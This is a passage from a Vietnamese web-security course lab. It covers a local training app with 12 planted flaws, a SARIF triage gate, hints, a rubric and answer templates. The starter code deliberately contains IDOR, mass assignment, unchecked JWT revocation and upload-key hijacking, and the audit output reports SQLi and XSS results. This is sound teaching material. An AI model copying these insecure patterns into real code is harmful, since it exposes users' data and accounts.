<li><strong>Nhiệm vụ 1 — Chụp lại mốc lỗi ban đầu 12 mục (Bài 10.1):</strong> Chạy <code>node chay/sec-10-5-lab/01-starter-studymart-audit.mjs</code> trên máy mình, đọc kỹ cả 12 dòng <code>[FAIL]</code> trải đều từ cấu hình tĩnh (<code>CHK-01..03</code>), HTTP trực tiếp (<code>HTTP-01..02</code>), phép thử kiểu DAST (<code>SCAN-01..02</code>) tới phép thử tin client (<code>REV-01..05</code>), và ánh xạ từng mục sang OWASP Top 10:2025 (ghi chú mốc 2021 ở mục đổi vị trí).</li>
<li><strong>Nhiệm vụ 2 — Lọc báo cáo SARIF 2.1.0 gộp ba công cụ (Bài 10.2):</strong> Chạy <code>node chay/sec-10-5-lab/02-sarif-triage-starter.mjs</code>. Đối chiếu vì sao 3 phát hiện là dương tính thật bắt buộc chặn phát hành, vì sao 2 ngoại lệ là dương tính giả hợp lệ, vì sao 1 miễn trừ (<code>fp-zap-missing-csp</code>) phải mở lại làm lỗi chặn vì <code>expiresOn</code> đã quá hạn, và giải thích vì sao 5 lỗi nghiệp vụ <code>[FN-MANUAL]</code> không hề hiện lên trong báo cáo máy quét.</li>
<li><strong>Nhiệm vụ 3 — Lần luồng dữ liệu và vá tận gốc đủ 12 lỗi (Bài 10.1–10.3):</strong> Sao chép <code>01-starter-studymart-audit.mjs</code> sang bản làm việc riêng của bạn và tự vá sạch từ cấu hình tĩnh, header/CORS, SQLi/XSS, giá/số lượng đơn hàng, IDOR (lỗi truy cập trái phép qua mã đối tượng), mass assignment (gán hàng loạt), thu hồi JWT theo <code>role_version</code> cho tới kiểu tệp &amp; chủ sở hữu khi tải tệp cho đến khi tất cả in <code>12/12 PASS -&gt; Release Gate: APPROVED</code>. <em>(Lưu ý về JWT: token tối giản trong lab bỏ qua <code>exp</code> cho gọn, nhưng ngoài thực tế JWT luôn phải có <code>exp</code> ngắn — ví dụ 5–15 phút — được server kiểm tra; đồng thời <code>role_version</code> thu hồi toàn bộ phiên theo từng user — muốn đăng xuất riêng từng thiết bị thì phải dùng bảng <code>sessions</code> hoặc danh sách mã token <code>jti</code>.)</em></li>
<li><strong>Nhiệm vụ 4 — Khoá chặt bản vá bằng cổng CI tự động (Bài 10.1 &amp; 10.3):</strong> Viết bộ test <code>node:test</code> kiểm chứng toàn bộ chốt phòng thủ ở server cộng thêm cổng kiểm hạn miễn trừ SARIF (chỉ xanh khi số dương tính thật đang mở = 0 và không có miễn trừ quá hạn), chạy bằng <code>node --test --test-reporter=spec</code>.</li>
<li><strong>Nhiệm vụ 5 — Chuẩn bị phần bảo vệ theo khung R-E-F-T &amp; STAR-S (Bài 10.4):</strong> Viết tóm tắt <strong>R-E-F-T</strong> 4 dòng cho tối thiểu 3 lỗi của StudyMart (gồm ít nhất 1 lỗi từ máy quét và 2 lỗi rà soát bằng mắt) kèm 1 câu chuyện <strong>STAR-S</strong> 60 giây sẵn sàng trả lời khi phỏng vấn OJT hoặc bảo vệ đồ án.</li>
</ol>

<p>Sơ đồ chồng tầng dưới đây cho thấy 4 lớp kiểm chứng khớp với nhau thế nào trên StudyMart để không một điểm mù nào làm sập bản phát hành:</p>

<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">Tầng 1 · Cấu hình &amp; Bí mật (10.1)</span><span class="lz-v">Kiểm tĩnh <code>next.config.mjs</code>, <code>Dockerfile</code> (khoá tag phiên bản + <code>USER</code> không phải root), và cấm bí mật trong <code>NEXT_PUBLIC_*</code>.</span></div>
<div class="lz-layer"><span class="lz-k">Tầng 2 · Biên HTTP &amp; DAST (10.1 + 10.2)</span><span class="lz-v">Đo trực tiếp <code>nosniff</code>, <code>X-Frame-Options</code>, <code>CSP</code> chặt, danh sách trắng CORS tường minh, SQLi UNION và Reflected XSS.</span></div>
<div class="lz-layer"><span class="lz-k">Tầng 3 · Cổng lọc SARIF (10.2)</span><span class="lz-v">Gộp báo cáo SARIF 2.1.0 từ CodeQL + Semgrep + ZAP, bắt buộc mọi miễn trừ dương tính giả đều có người chịu trách nhiệm và ngày hết hạn — quá hạn là CI báo đỏ.</span></div>
<div class="lz-layer"><span class="lz-k">Tầng 4 · Chân lý Server &amp; Test hồi quy (10.3 + 10.4)</span><span class="lz-v">Vá lỗi luồng dữ liệu (giá từ DB, lọc <code>owner_id</code>, danh sách trường cho phép, đối chiếu <code>role_version</code>, kiểm kiểu &amp; chủ khoá tệp), khoá bằng <code>node:test</code> và giải trình được theo R-E-F-T.</span></div>
</div>

<h3>3. Mã khởi đầu chạy thật: Ứng dụng StudyMart có lỗ và bộ lọc SARIF 2.1.0</h3>

<div class="callout warn"><strong>Quy tắc đạo đức &amp; an toàn cho mọi demo trong bài lab:</strong> Toàn bộ chương trình trong <code>chay/sec-10-5-lab/</code> chỉ mở cổng cục bộ <code>127.0.0.1</code> (cổng <code>18581</code>–<code>18583</code>), dùng cơ sở dữ liệu SQLite trong bộ nhớ RAM và thư mục tạm tạo bằng <code>fs.mkdtempSync</code>, rồi tự đóng server và xoá sạch thư mục tạm trong <code>finally</code> / <code>test.after</code>. Tuyệt đối không chạy phép thử SQLi, XSS, IDOR hay chiếm khoá tệp lên bất kỳ máy chủ, cổng trường học hay trang web thật nào khi chưa có văn bản cho phép.</div>

<p><strong>Nhắc nhanh cú pháp Node.js trước khi chạy:</strong> Mô-đun có sẵn <code>node:sqlite</code> (<code>DatabaseSync</code>) chạy trực tiếp không cần cờ từ Node &ge; 22.13 / 23.4 (in dòng <code>ExperimentalWarning</code> là bình thường; trên Node 22.5–22.12 cần thêm cờ <code>--experimental-sqlite</code>). <code>Buffer.from(str, 'base64url')</code> mã hoá/giải mã Base64 an toàn cho URL dùng trong JWT, còn <code>crypto.timingSafeEqual(bufA, bufB)</code> thực hiện so sánh hằng thời gian (constant-time comparison) giữa hai bộ đệm cùng độ dài để tránh rò chữ ký qua độ trễ phản hồi. Lưu ý: bài lab viết hàm ký/xác minh HMAC-SHA256 gọn nhẹ bằng <code>node:crypto</code> để chạy được ngay không cần <code>npm install</code>; ở dự án chạy thật, luôn dùng thư viện uy tín như <code>jose</code> hoặc <code>jsonwebtoken</code> có khoá cứng danh sách thuật toán <code>algorithms</code>.</p>

<p><strong>Mã khởi đầu 1 — Chạy mốc lỗi của StudyMart (<code>chay/sec-10-5-lab/01-starter-studymart-audit.mjs</code>):</strong> Dưới đây là các nhánh xử lý cố ý cài lỗ cùng khung kiểm toán (toàn bộ tệp chạy được nằm trong <code>chay/sec-10-5-lab/01-starter-studymart-audit.mjs</code>):</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-10-5-lab/01-starter-studymart-audit.mjs (các nhánh có lỗ chính + tổng quan kiểm toán)</span>
<span class="tok-comment">// Chạy: node chay/sec-10-5-lab/01-starter-studymart-audit.mjs</span>
import http from 'node:http';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import crypto from 'node:crypto';
import { DatabaseSync } from 'node:sqlite';

const PORT = 18581;
const JWT_SECRET = 'lab10-starter-secret-do-not-hardcode';

function verifyTokenVulnerable(token) {
  if (!token) return null;
  const parts = token.split('.');
  if (parts.length !== 3) return null;
  const expected = crypto.createHmac('sha256', JWT_SECRET)
    .update(&#96;&#36;{parts[0]}.&#36;{parts[1]}&#96;).digest('base64url');
  if (parts[2] !== expected) return null;
  <span class="tok-comment">// LỖI (REV-04): chỉ kiểm chữ ký — không đối chiếu rv với db.role_version!</span>
  return JSON.parse(Buffer.from(parts[1], 'base64url').toString('utf8'));
}

<span class="tok-comment">// Bên trong server HTTP cục bộ (127.0.0.1:18581) — trích đoạn mã thật có lỗ:</span>
<span class="tok-comment">// Cũng có lỗ trong cùng tệp: CORS phản chiếu Origin + Credentials, SQLi nối chuỗi, /preview in thẳng HTML, tính giá từ body.unitPrice * body.qty</span>

if (req.method === 'GET' &amp;&amp; url.pathname.startsWith('/api/orders/')) {
  const orderId = url.pathname.split('/').pop();
  <span class="tok-comment">// LỖI (REV-02 IDOR): truy vấn theo id mà thiếu kiểm owner_id = claims.sub</span>
  const order = db.prepare('SELECT * FROM orders WHERE id = ?').get(orderId);
  res.writeHead(order ? 200 : 404, { 'Content-Type': 'application/json' });
  res.end(JSON.stringify(order || { error: 'NOT_FOUND' }));
  return;
}

if (req.method === 'PATCH' &amp;&amp; url.pathname === '/api/profile') {
  const body = await readJson(req);
  <span class="tok-comment">// LỖI (REV-03 Mass Assignment): cập nhật thẳng role từ JSON client gửi lên</span>
  const nextName = body.displayName ?? 'An Nguyen';
  const nextRole = body.role ?? claims.role;
  db.prepare('UPDATE users SET display_name = ?, role = ? WHERE id = ?').run(nextName, nextRole, claims.sub);
}

if (req.method === 'POST' &amp;&amp; url.pathname === '/api/uploads/presign') {
  const body = await readJson(req);
  <span class="tok-comment">// LỖI (REV-05a): ký thẳng contentType client gửi (cho phép image/svg+xml)</span>
  const objectKey = &#96;uploads/&#36;{claims.sub}/&#36;{body.filename}&#96;;
  res.end(JSON.stringify({ objectKey, signedContentType: body.contentType }));
}

if (req.method === 'POST' &amp;&amp; url.pathname === '/api/uploads/complete') {
  const body = await readJson(req);
  <span class="tok-comment">// LỖI (REV-05b): chỉ kiểm tiền tố ^uploads/, không kiểm chủ sở hữu khoá!</span>
  if (!/^uploads&#92;//.test(body.objectKey || '')) { res.writeHead(400); res.end(); return; }
  db.prepare('INSERT OR REPLACE INTO uploads VALUES (?, ?, ?)').run(body.objectKey, claims.sub, 'application/octet-stream');
}</code></pre>

<p>Kết quả chạy thật lệnh <code>node chay/sec-10-5-lab/01-starter-studymart-audit.mjs</code>:</p>
<div class="out">=== LAB 10 STARTER AUDIT: StudyMart (VULNERABLE BASELINE) ===
[FAIL] CHK-01 (10.1-Static) -&gt; next.config.mjs exposes poweredByHeader &amp; wildcard remotePatterns
[FAIL] CHK-02 (10.1-Static) -&gt; Dockerfile uses :latest and runs as root
[FAIL] CHK-03 (10.1-Static) -&gt; Frontend references NEXT_PUBLIC_PAYMENT_WEBHOOK_SECRET
[FAIL] HTTP-01 (10.1-HTTP) -&gt; Missing nosniff / CSP headers
[FAIL] HTTP-02 (10.1-HTTP) -&gt; Reflected arbitrary Origin with Credentials: true
[FAIL] SCAN-01 (10.2-DAST) -&gt; SQLi UNION dumped users (3 rows)
[FAIL] SCAN-02 (10.2-DAST) -&gt; Reflected raw &lt;script&gt; tag in /preview
[FAIL] REV-01 (10.3-Manual) -&gt; Tampered order accepted with totalVnd=-5000
[FAIL] REV-02 (10.3-Manual) -&gt; IDOR read Binh order status=200 owner=u-binh
[FAIL] REV-03 (10.3-Manual) -&gt; Mass assignment escalated An to role=admin
[FAIL] REV-04 (10.3-Manual) -&gt; Old JWT still worked after password change (status=200, db_rv=2)
[FAIL] REV-05 (10.3-Manual) -&gt; Signed image/svg+xml; complete hijacked Binh key status=200
Baseline Score: 0/12 PASS -&gt; Release Gate: BLOCKED</div>

<p><strong>Hai lưu ý ranh giới quan trọng trước khi vá:</strong> (1) <strong>CORS chỉ có tác dụng với trình duyệt</strong> — danh sách trắng CORS ngăn trang web độc đọc phản hồi xuyên nguồn trong trình duyệt nạn nhân, nhưng <em>không</em> chặn <code>curl</code>, script hay kẻ xấu gọi thẳng API, nên đừng bao giờ nhầm CORS là lớp bảo vệ API thay cho xác thực/phân quyền (<a href="/courses/web-security/learn?lessonSlug=sec-5-2-cors">Bài 5.2</a>). (2) <strong><code>escapeHtml</code> chỉ đủ cho ngữ cảnh nội dung thẻ HTML</strong> (như <code>&lt;p&gt;...&lt;/p&gt;</code>) — nó <em>không</em> đủ an toàn bên trong thuộc tính HTML không bọc nháy, khối <code>&lt;script&gt;</code> hay đích URL như <code>href="javascript:..."</code> (<a href="/courses/web-security/learn?lessonSlug=sec-2-2-react">Bài 2.2</a>).</p>

<p><strong>Mã khởi đầu 2 — Chạy bộ lọc báo cáo SARIF 2.1.0 gộp ba công cụ (<code>chay/sec-10-5-lab/02-sarif-triage-starter.mjs</code>):</strong> Chương trình mô phỏng kết quả gộp của CodeQL, Semgrep và ZAP đối chiếu với tệp ngoại lệ <code>triage-baseline.json</code> của nhóm, khớp từng cảnh báo qua <strong>fingerprint</strong> (dấu vân tay định danh ổn định của một lỗi xuyên suốt các lần quét để miễn trừ không bị lệch khi số dòng mã thay đổi; <a href="/courses/web-security/learn?lessonSlug=sec-10-2-cong-cu">Bài 10.2</a>). Hàm cốt lõi <code>evaluateSarifGate</code> được export sẵn để bộ test CI ở Lời giải 4 import và kiểm tra trực tiếp cùng một mã cổng thật:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-10-5-lab/02-sarif-triage-starter.mjs (hàm cổng lọc SARIF 2.1.0 được export)</span>
<span class="tok-comment">// Chạy: node chay/sec-10-5-lab/02-sarif-triage-starter.mjs</span>
export const EVAL_DATE = '2026-12-01';

<span class="tok-comment">// Mọi mục miễn trừ trong baseline đều phải ghi owner, reason và expiresOn (YYYY-MM-DD):</span>
<span class="tok-comment">// - 'fp-seed-static-sql': FALSE_POSITIVE, expiresOn: '2027-06-01' (còn hạn)</span>
<span class="tok-comment">// - 'fp-test-fixture-html': FALSE_POSITIVE, expiresOn: '2027-06-01' (còn hạn)</span>
<span class="tok-comment">// - 'fp-zap-missing-csp': ACCEPTED_TEMP_RISK, expiresOn: '2026-03-01' (ĐÃ QUÁ HẠN!)</span>

export function evaluateSarifGate(parsed, baseline, evalDate = EVAL_DATE) {
  const blocking = [], validSuppressed = [], expired = [];
  for (const run of parsed.runs) {
    const tool = run.tool.driver.name;
    for (const r of run.results) {
      const fp = r.fingerprints.primary;
      const uri = r.locations[0].physicalLocation.artifactLocation.uri;
      const line = r.locations[0].physicalLocation.region.startLine;
      const entry = baseline[fp];

      if (!entry) {
        blocking.push({ tool, ruleId: r.ruleId, fp, loc: &#96;&#36;{uri}:&#36;{line}&#96;, status: 'ACTIVE_TP' });
      } else if (entry.expiresOn &lt; evalDate) {
        expired.push({ tool, ruleId: r.ruleId, fp, loc: &#96;&#36;{uri}:&#36;{line}&#96;, expiresOn: entry.expiresOn });
      } else {
        validSuppressed.push({ tool, ruleId: r.ruleId, fp, owner: entry.owner, expiresOn: entry.expiresOn });
      }
    }
  }
  const totalBlocking = blocking.length + expired.length;
  return { verdict: totalBlocking === 0 ? 'PASS' : 'FAIL', totalBlocking, blocking, expired, validSuppressed };
}</code></pre>

<p>Kết quả chạy thật lệnh <code>node chay/sec-10-5-lab/02-sarif-triage-starter.mjs</code>:</p>
<div class="out">=== LAB 10 SARIF 2.1.0 TRIAGE REPORT (Eval Date: 2026-12-01) ===
Active True Positives (must fix): 3
  [BLOCK-TP] CodeQL | js/sql-injection @ src/routes/materials.ts:42
  [BLOCK-TP] Semgrep | org.nextjs.no-public-secret @ src/frontend/checkout.tsx:1
  [BLOCK-TP] ZAP | 40012-reflected-xss @ http://127.0.0.1:18581/preview:1
Expired Waivers (re-opened as blocking): 1
  [EXPIRED]  ZAP | 10038-csp-missing @ http://127.0.0.1:18581/preview:1 (expired 2026-03-01)
Valid Documented False Positives (suppressed): 2
  [FP-OK]    CodeQL | js/sql-injection (owner=cuong.nguyen, until=2027-06-01)
  [FP-OK]    Semgrep | javascript.express.security.audit.xss.direct-response-write (owner=cuong.nguyen, until=2027-06-01)
Scanner Blind Spots (False Negatives found via 10.3 manual review): 5
  [FN-MANUAL] REV-01: POST /api/orders trusts client unitPrice &amp; negative qty (A06:2025)
  [FN-MANUAL] REV-02: GET /api/orders/:id missing owner_id filter -&gt; IDOR (A01:2025)
  [FN-MANUAL] REV-03: PATCH /api/profile mass assignment updates role=admin (A01:2025)
  [FN-MANUAL] REV-04: Password change bumps role_version but JWT middleware never checks it (A07:2025)
  [FN-MANUAL] REV-05: Upload presign signs image/svg+xml &amp; complete skips key ownership (A01:2025)
SARIF Gate Verdict: FAIL (4 scanner blocking + 5 manual logic bugs)</div>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — tin rằng “CI máy quét báo xanh” là an toàn khi miễn trừ không có ngày hết hạn hoặc chưa rà soát nghiệp vụ.</strong> Nhìn kỹ output SARIF ngay trên: kể cả khi nhóm sửa xong 3 dương tính thật, một miễn trừ thiếu CSP đã quá hạn (<code>2026-03-01</code>) sẽ âm thầm biến giải pháp tạm 2 tuần thành lỗ hổng vĩnh viễn nếu CI không kiểm <code>expiresOn &lt; evalDate</code>. Nặng hơn nữa, CodeQL, Semgrep và ZAP trả về <strong>0 cảnh báo</strong> cho toàn bộ 5 lỗi <code>REV-01..05</code> vì máy quét không thể đoán luật nghiệp vụ của bạn (ví dụ <code>unitPrice</code> phải lấy từ CSDL, hay <code>role_version</code> phải khớp trên mọi tuyến REST). Máy quét tự động là mức sàn, không bao giờ là mức trần.</p></div>

<h3>4. Gợi ý theo 3 bậc (tự làm trước khi đọc bậc tiếp theo)</h3>
<p>Hãy đi từng bậc một. Đọc Bậc 1 trước; chỉ sang Bậc 2 khi bạn thật sự kẹt, và chỉ xem Bậc 3 để đối chiếu thiết kế bản vá trước khi mở phần lời giải đầy đủ.</p>

<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Bậc 1 — Hướng nghĩ &amp; cách gom nhóm 12 lỗi</div><div class="lz-nsub">Chia 12 mục lỗi thành 4 giỏ rõ ràng: (a) <strong>Cấu hình &amp; Bí mật</strong> (<code>CHK-01..03</code>: bỏ wildcard, bỏ chạy quyền root, bỏ bí mật khỏi <code>NEXT_PUBLIC_*</code>); (b) <strong>Biên HTTP</strong> (<code>HTTP-01..02</code>: gắn bộ header nền cho mọi phản hồi và dùng danh sách trắng <code>Set</code> tường minh cho CORS); (c) <strong>Ranh giới cú pháp</strong> (<code>SCAN-01..02</code>: tách dữ liệu SQL bằng tham số <code>?</code> và escape HTML cho dữ liệu chưa tin cậy); (d) <strong>Server là nguồn chân lý duy nhất</strong> (<code>REV-01..05</code>: không tin giá, vai trò, chủ sở hữu, token cũ hay kiểu/khoá tệp từ client).</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Bậc 2 — Đích danh hàm, header và mã OWASP Top 10:2025</div><div class="lz-nsub"><code>CHK-01..03</code> + <code>HTTP-01..02</code> thuộc <strong>A02:2025 Security Misconfiguration</strong> (riêng <code>CHK-03</code> ghi thêm <strong>A02 / lộ bí mật</strong> ra trình duyệt — đặt <code>poweredByHeader: false</code>, tên miền CDN cụ thể trong <code>remotePatterns</code>, <code>FROM node:22.13-alpine</code> + <code>USER node</code>, <code>X-Content-Type-Options: nosniff</code>, <code>X-Frame-Options: DENY</code>, <code>Content-Security-Policy</code>). <code>SCAN-01..02</code> thuộc <strong>A05:2025 Injection</strong> (trước là A03:2021). Lưu ý rằng CORS chỉ có tác dụng với trình duyệt (không chặn <code>curl</code> hay gọi thẳng API), còn <code>escapeHtml</code> chỉ đủ cho ngữ cảnh nội dung thẻ HTML (không đủ trong thuộc tính, khối <code>&lt;script&gt;</code> hay URL <code>javascript:</code>). <code>REV-01</code> thuộc <strong>A06:2025 Insecure Design</strong> (kiểm <code>Number.isInteger(qty) &amp;&amp; qty &gt;= 1 &amp;&amp; qty &lt;= 20</code> và tra <code>price_vnd</code> từ bảng <code>materials</code>). <code>REV-02, REV-03, REV-05</code> thuộc <strong>A01:2025 Broken Access Control</strong>. <code>REV-04</code> thuộc <strong>A07:2025 Authentication Failures</strong>.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Bậc 3 — Khung mã gần sát lời giải</div><div class="lz-nsub">Trong <code>verifySession(token, db)</code>: kiểm <code>header.alg === 'HS256'</code>, so chữ ký bằng <code>crypto.timingSafeEqual</code> (kiểm bằng độ dài byte trước), đọc <code>SELECT id, email, role, role_version FROM users WHERE id = ?</code> và trả <code>401 SESSION_REVOKED</code> nếu <code>claims.rv !== user.role_version</code>. Tại <code>GET /api/orders/:id</code>: lọc <code>WHERE id = ? AND owner_id = ?</code> và trả <code>404</code>. Tại <code>PATCH /api/profile</code>: chỉ cập nhật cột <code>display_name</code>. Với tải tệp: viết hàm <code>safePresignContentType</code> hạ HTML/SVG/JS/XML (theo MIME <em>hoặc</em> đuôi tệp) xuống <code>application/octet-stream</code>, server tự sinh khoá <code>uploads/&lt;userId&gt;/&lt;uuid&gt;-&lt;safeName&gt;</code>, và kiểm <code>keyBelongsToUser</code> (chặn <code>..</code>, <code>&#92;</code> và tiền tố người khác bằng <code>403 KEY_NOT_OWNED</code>).</div></div></div>
</div>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — chỉ vá đúng một tuyến dễ thấy mà bỏ sót tuyến anh em hoặc tuyến gia hạn token.</strong> Hãy nhớ bài học từ dự án sinh viên thật ở Bài <a href="/courses/web-security/learn?lessonSlug=sec-10-1-checklist">10.1</a> và Bài <a href="/courses/web-security/learn?lessonSlug=sec-10-3-ra-soat">10.3</a>: tăng <code>role_version</code> lúc đổi mật khẩu là vô nghĩa nếu <code>/api/me</code> hay <code>/auth/refresh</code> quên đối chiếu số đó; làm sạch kiểu tệp ở một tuyến upload vẫn để hở hệ thống nếu tuyến presign thứ hai hoặc cron dọn rác bỏ qua hàm kiểm dùng chung. Luôn truy vết <em>ngược</em> từ đích nguy hiểm (SQL, khoá lưu trữ, chốt phiên) lên mọi nơi gọi để chắc chắn 100% tuyến đều đi qua cùng một chốt chặn.</p></div>

<h3>5. Bảng tiêu chí chấm điểm (Rubric — tổng 10 điểm)</h3>
<p>Hãy tự chấm bài nghiêm túc theo bảng tiêu chí kiểm chứng được bên dưới trước khi đánh dấu hoàn thành. Mọi điểm số đều phải có output thật hoặc test xanh đi kèm — không bao giờ chấm “ước lượng bằng mắt”.</p>

<table>
<thead>
<tr><th>Tiêu chí</th><th>Điểm tối đa</th><th>Bằng chứng đạt trọn điểm</th><th>Lý do hay bị trừ điểm</th></tr>
</thead>
<tbody>
<tr><td><strong>1. Tăng cứng cấu hình tĩnh &amp; biên HTTP (10.1)</strong></td><td><strong>2.0</strong></td><td><code>CHK-01..03</code> và <code>HTTP-01..02</code> đều <code>[PASS]</code>: <code>next.config.mjs</code> chặt, <code>Dockerfile</code> khoá phiên bản + non-root, không có bí mật trong <code>NEXT_PUBLIC_*</code>, đủ <code>nosniff</code>/<code>DENY</code>/<code>CSP</code>, CORS theo danh sách trắng tường minh.</td><td>Phản chiếu tuỳ ý <code>Origin</code> hoặc đặt <code>Access-Control-Allow-Origin: *</code> kèm credentials, hay quên dòng <code>USER node</code> trong Dockerfile.</td></tr>
<tr><td><strong>2. Lọc SARIF 2.1.0 &amp; kỷ luật miễn trừ (10.2)</strong></td><td><strong>2.0</strong></td><td>Phân loại đúng đủ 6 mục SARIF (3 TP, 2 FP hợp lệ có chủ + lý do + ngày hết hạn tương lai, 1 miễn trừ quá hạn bị chặn lại) VÀ ghi đủ 5 lỗi FN rà soát bằng mắt.</td><td>Tắt cảnh báo ZAP hàng loạt không đặt ngày hết hạn, hoặc tin rằng 0 lỗi SARIF đồng nghĩa không còn lỗ hổng bảo mật.</td></tr>
<tr><td><strong>3. Vá tận gốc lỗi injection (SQLi/XSS) &amp; tin client (10.2 + 10.3)</strong></td><td><strong>3.0</strong></td><td><code>SCAN-01..02</code> và <code>REV-01..05</code> đều <code>[PASS]</code>: SQL tham số hoá, escape HTML, lấy giá từ DB &amp; chặn số lượng âm, lọc <code>owner_id</code>, danh sách trắng trường DTO, kiểm <code>role_version</code> trả <code>401 SESSION_REVOKED</code>, hạ kiểu tệp nguy hiểm + <code>403 KEY_NOT_OWNED</code>.</td><td>Lọc dấu nháy đơn bằng tay thay vì tham số hoá SQL; chỉ chặn <code>qty &gt; 0</code> ở giao diện; vẫn trả <code>200</code> cho JWT cũ sau đổi mật khẩu; chỉ kiểm regex <code>^uploads/</code> khi xác nhận khoá tệp.</td></tr>
<tr><td><strong>4. Cổng test hồi quy CI bằng <code>node:test</code> (10.1 + 10.3)</strong></td><td><strong>1.5</strong></td><td>Cả 8 ca test (<code>LAB10-01..08</code>) xanh khi chạy <code>node --test --test-reporter=spec</code>, phủ cả chốt bảo mật lẫn cổng hạn SARIF, đóng sạch server/DB sau test.</td><td>Chỉ test luồng thuận (trả <code>200</code>) mà không bắn payload tấn công và không kiểm mã chặn âm tính (<code>400</code>/<code>401</code>/<code>403</code>/<code>404</code>).</td></tr>
<tr><td><strong>5. Trình bày bảo vệ R-E-F-T &amp; STAR-S (10.4)</strong></td><td><strong>1.5</strong></td><td>Viết đủ 4 ý R-E-F-T rõ ràng cho tối thiểu 3 lỗi (khớp đúng mục OWASP Top 10:2025) + 1 câu chuyện STAR-S gọn gàng sẵn sàng cho OJT/bảo vệ đồ án.</td><td>Đọc thuộc lòng định nghĩa sách giáo khoa mà không nêu được đòn khai thác cụ thể, bản vá ở server, ca test khoá lỗi và đánh đổi kỹ thuật.</td></tr>
</tbody>
</table>

<h3>6. Bảo vệ báo cáo theo khung R-E-F-T &amp; STAR-S — và góc Spring Boot / Java</h3>
<p>Trước khi mở mã lời giải, hãy đối chiếu những kiểu “vá tạm / trả lời yếu” hay gặp với cách làm tận gốc ăn trọn điểm trong buổi review và phỏng vấn:</p>

<table>
<thead>
<tr><th>Hạng mục</th><th>Cách làm chưa đủ / trả lời yếu</th><th>Cách vá tận gốc / trả lời R-E-F-T ghi điểm</th></tr>
</thead>
<tbody>
<tr><td><strong>Miễn trừ SARIF quá hạn</strong></td><td>“Sửa <code>expiresOn</code> lùi thêm 1 năm cho CI xanh kịp thứ Sáu.”</td><td>Mở lại cảnh báo thiếu CSP làm lỗi chặn phát hành, bổ sung header <code>Content-Security-Policy</code> tận gốc, xoá miễn trừ và khoá bằng test <code>LAB10-01</code>.</td></tr>
<tr><td><strong>SQL injection</strong></td><td>“Dùng <code>replaceAll("'", "")</code> xoá dấu nháy đơn trong <code>q</code>.”</td><td>Dùng truy vấn tham số hoá (<code>WHERE title LIKE ?</code>) để tách biệt cú pháp SQL với dữ liệu (<strong>A05:2025</strong>), kèm test hồi quy UNION (<code>LAB10-02</code>).</td></tr>
<tr><td><strong>Giá &amp; số lượng đặt hàng</strong></td><td>“Chặn số âm bằng thuộc tính <code>min=1</code> trên ô <code>&lt;input&gt;</code> React.”</td><td>Kiểm <code>Number.isInteger(qty) &amp;&amp; qty &gt;= 1 &amp;&amp; qty &lt;= 20</code> tại server và tra <code>price_vnd</code> trực tiếp từ bảng <code>materials</code> trong CSDL (<strong>A06:2025</strong>), phớt lờ hoàn toàn <code>unitPrice</code> client gửi.</td></tr>
<tr><td><strong>Thu hồi JWT</strong></td><td>“Xoá JWT khỏi <code>localStorage</code> lúc người dùng đổi mật khẩu.”</td><td>Xoá ở trình duyệt không làm chết bản sao kẻ xấu đã trộm; luôn đặt <code>exp</code> ngắn cho access JWT (ví dụ 5–15 phút), tăng <code>role_version</code> trong DB và kiểm <code>claims.rv === user.role_version</code> trên mọi tuyến bảo vệ lẫn tuyến refresh (<code>401 SESSION_REVOKED</code>, <strong>A07:2025</strong>). Vì <code>role_version</code> thu hồi toàn bộ phiên theo từng user, muốn đăng xuất từng thiết bị riêng lẻ hãy dùng bảng <code>sessions</code> hoặc <code>jti</code>.</td></tr>
<tr><td><strong>Tải tệp presigned URL</strong></td><td>“Kiểm <code>/^uploads&#92;//.test(objectKey)</code> và tin <code>Content-Type</code> client gửi.”</td><td>Hạ các kiểu nội dung chủ động (HTML/SVG/JS/XML theo MIME hoặc đuôi) xuống <code>application/octet-stream</code> qua một hàm dùng chung, server tự sinh khoá UUID dưới <code>uploads/&lt;userId&gt;/</code>, và bắt buộc kiểm <code>keyBelongsToUser</code> (<code>403 KEY_NOT_OWNED</code>) ở cả bước complete lẫn cron dọn rác.</td></tr>
</tbody>
</table>

<p><strong>Hai mẫu trả lời R-E-F-T chuẩn bạn có thể điều chỉnh ngay cho StudyMart:</strong></p>
<ul>
<li><strong>REV-04 (JWT cũ còn sống sau khi đổi mật khẩu):</strong> <em>(R)</em> Lỗi thu hồi phiên (<strong>A07:2025 Authentication Failures</strong>) — đổi mật khẩu đã tăng <code>role_version</code> trong SQLite nhưng middleware xác thực JWT chỉ kiểm chữ ký HMAC. <em>(E)</em> Kẻ tấn công giữ JWT bị rò vẫn gọi được <code>GET /api/me</code> và các API riêng tư ngay cả sau khi nạn nhân đổi mật khẩu. <em>(F)</em> Hàm <code>verifySession</code> tập trung khoá cứng <code>alg === 'HS256'</code>, so chữ ký bằng <code>timingSafeEqual</code> và đối chiếu <code>claims.rv === user.role_version</code>, trả <code>401 SESSION_REVOKED</code> và chỉ cấp token mới cho phiên đang thao tác. Ngoài thực tế, JWT luôn phải có <code>exp</code> ngắn (ví dụ 5–15 phút) và được kiểm trên mọi request; đồng thời <code>role_version</code> thu hồi theo từng user — muốn đăng xuất riêng từng thiết bị thì phải dùng bảng <code>sessions</code> hoặc quản lý mã token <code>jti</code>. <em>(T)</em> Khoá bằng ca test <code>LAB10-06</code>; đánh đổi là thêm một lần tra DB/Redis nhẹ mỗi request (hoặc dùng access token sống ngắn kết hợp kiểm phiên bản ở refresh token).</li>
